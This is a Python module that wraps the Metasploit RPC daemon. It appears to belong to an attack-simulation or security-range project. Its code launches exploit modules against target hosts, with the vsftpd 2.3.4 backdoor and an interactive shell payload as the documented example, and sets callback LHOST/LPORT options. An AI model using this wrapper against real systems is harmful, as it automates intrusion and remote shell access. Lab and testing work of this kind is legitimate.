#!/usr/bin/env python3
"""Thin Metasploit RPC wrapper (pymetasploit3 -> msfrpcd).

Default exploit path for the real track is the msf-free vsftpd backdoor
(attacker_actions.exploit_vsftpd_backdoor), which needs none of this. This
module is the alternative "real Metasploit module" path from the plan: a
persistent msfrpcd session driven over RPC (far faster than spawning
``msfconsole -r`` per attempt).

Start the daemon once, out of band:
    msfrpcd -P <password> -S -a 127.0.0.1 -p 55553
then:
    msf = MetasploitSession(password=<password>); msf.connect()
    msf.run_exploit("unix/ftp/vsftpd_234_backdoor", "cmd/unix/interact",
                    {"RHOSTS": ip, "RPORT": 21})
Success is judged by the CallbackListener, not by parsing msf output.
"""
from __future__ import annotations


class MetasploitSession:
    def __init__(self, password="msf", host="127.0.0.1", port=55553, ssl=True):
        self.password = password
        self.host = host
        self.port = port
        self.ssl = ssl
        self.client = None

    def connect(self):
        try:
            from pymetasploit3.msfrpc import MsfRpcClient
        except ImportError as e:
            raise RuntimeError(
                "pymetasploit3 not installed; use the vsftpd backdoor path, or "
                "`uv add pymetasploit3` and start msfrpcd.") from e
        self.client = MsfRpcClient(self.password, server=self.host,
                                   port=self.port, ssl=self.ssl)
        return self

    def run_exploit(self, module, payload, options):
        """Fire a module and return the msf job id. module e.g.
        'unix/ftp/vsftpd_234_backdoor'; options sets RHOSTS/RPORT/LHOST/LPORT."""
        if self.client is None:
            self.connect()
        exp = self.client.modules.use("exploit", module)
        for k, v in options.items():
            if k.upper() in ("LHOST", "LPORT", "PAYLOAD"):
                continue
            exp[k] = v
        pay = self.client.modules.use("payload", payload)
        for k in ("LHOST", "LPORT"):
            if k in options:
                pay[k] = options[k]
        return exp.execute(payload=pay)

    def sessions(self):
        return self.client.sessions.list if self.client else {}
